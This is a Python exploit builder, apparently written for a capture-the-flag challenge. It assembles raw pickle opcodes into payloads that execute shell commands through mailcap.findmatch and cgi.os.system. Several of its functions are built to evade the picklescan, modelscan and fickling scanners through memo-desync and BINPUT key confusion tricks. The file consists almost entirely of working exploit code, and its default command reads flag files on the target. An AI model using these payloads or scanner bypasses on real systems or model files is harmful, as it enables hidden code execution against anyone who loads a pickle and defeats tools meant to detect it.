#!/usr/bin/env python3
"""
one-pickle exploit builder

Status: remote still blocked by picklescan Innocuous + modelscan TypeError on
the known BINGET+MEMOIZE desync. This file builds the best candidate payloads.

## Working pieces
1. mailcap.findmatch RCE — passes modelscan + fickling (with BUILD), not picklescan
2. BINGET+MEMOIZE memo value desync (writeup / picklescan ≤1.0.5):
   scanner recovers ('0','1') / Suspicious; runtime gets real module/name
   → picklescan CLI clean (issues_count=0) but challenge wants Innocuous
   → modelscan TypeError on int module names → result['errors'] → "no"
3. ICTF sequential BINPUT keys — FIXED in stock 1.0.5 (memo[op_value])

## Challenge gates (main.py)
- modelscan: no issues AND no errors
- picklescan: not scan_err, issues_count==0, ALL globals Innocuous (or empty)
- fickling.is_likely_safe
- pickle.load → need RCE for flag at /srv/flag-*.txt
"""
import sys
import struct


def sbu(s: str) -> bytes:
    b = s.encode()
    return b"\x8c" + bytes([len(b)]) + b


def binput(n: int) -> bytes:
    return b"q" + bytes([n])


def binget(n: int) -> bytes:
    return b"h" + bytes([n])


def memoize() -> bytes:
    return b"\x94"


def build_direct_mailcap(cmd: str) -> bytes:
    """Direct mailcap.findmatch — modelscan+fickling OK, picklescan Suspicious."""
    p = b"\x80\x04"
    p += sbu("mailcap") + sbu("findmatch") + b"\x93"
    p += b"("
    p += b"}"
    p += sbu("application/x-pwn")
    p += b"]"
    p += b"}"
    p += sbu("test") + sbu(cmd) + b"s"
    p += sbu("view") + sbu("true") + b"s"
    p += b"a"
    p += b"s"
    p += sbu("application/x-pwn")
    p += b"tR}b."
    return p


def build_desync_mailcap(cmd: str) -> bytes:
    """
    BINGET+MEMOIZE value desync (picklescan memo stores BINGET key int, VM stores string).
    Runtime: mailcap.findmatch RCE
    Scanner: ('0','1') Suspicious; modelscan TypeError on ints
    fickling: True
    """
    p = b"\x80\x04"
    # memo[0]=mailcap, memo[1]=findmatch (both agree)
    p += sbu("mailcap") + memoize()
    p += sbu("findmatch") + memoize()
    p += b"00"  # POP POP
    # desync re-memoize
    p += binget(0) + memoize()  # sc memo[2]=0, rt memo[2]=mailcap
    p += binget(1) + memoize()  # sc memo[3]=1, rt memo[3]=findmatch
    p += b"00"
    # STACK_GLOBAL via desynced slots
    p += binget(2) + binget(3) + b"\x93"
    # findmatch(caps, mime) + BUILD for fickling
    p += b"("
    p += b"}"
    p += sbu("application/x-pwn")
    p += b"]"
    p += b"}"
    p += sbu("test") + sbu(cmd) + b"s"
    p += sbu("view") + sbu("true") + b"s"
    p += b"a"
    p += b"s"
    p += sbu("application/x-pwn")
    p += b"tR}b."
    return p


def build_ictf_mailcap(cmd: str) -> bytes:
    """ICTF sequential-key confusion — only works on buggy picklescan (pre-fix BINPUT)."""
    p = b"\x80\x04"
    p += sbu("mailcap") + binput(2)
    p += sbu("findmatch") + binput(3)
    p += sbu("collections") + binput(0)
    p += sbu("OrderedDict") + binput(1)
    p += binget(2) + binget(3) + b"\x93"
    p += b"("
    p += b"}"
    p += sbu("application/x-pwn")
    p += b"]"
    p += b"}"
    p += sbu("test") + sbu(cmd) + b"s"
    p += sbu("view") + sbu("true") + b"s"
    p += b"a"
    p += b"s"
    p += sbu("application/x-pwn")
    p += b"tR}b."
    return p


def build_cgi_os_system(cmd: str) -> bytes:
    """cgi.os.system via dotted find_class — modelscan clean, picklescan Suspicious."""
    p = b"\x80\x04" + sbu("cgi") + sbu("os.system") + b"\x93" + sbu(cmd) + b"\x85R."
    return p


if __name__ == "__main__":
    cmd = (
        sys.argv[2]
        if len(sys.argv) > 2
        else "cat /srv/flag-*.txt 2>/dev/null; ls /srv/ 2>/dev/null"
    )
    kind = sys.argv[1] if len(sys.argv) > 1 else "desync"
    builders = {
        "direct": build_direct_mailcap,
        "desync": build_desync_mailcap,
        "ictf": build_ictf_mailcap,
        "cgi": build_cgi_os_system,
    }
    payload = builders[kind](cmd)
    print(payload.hex())
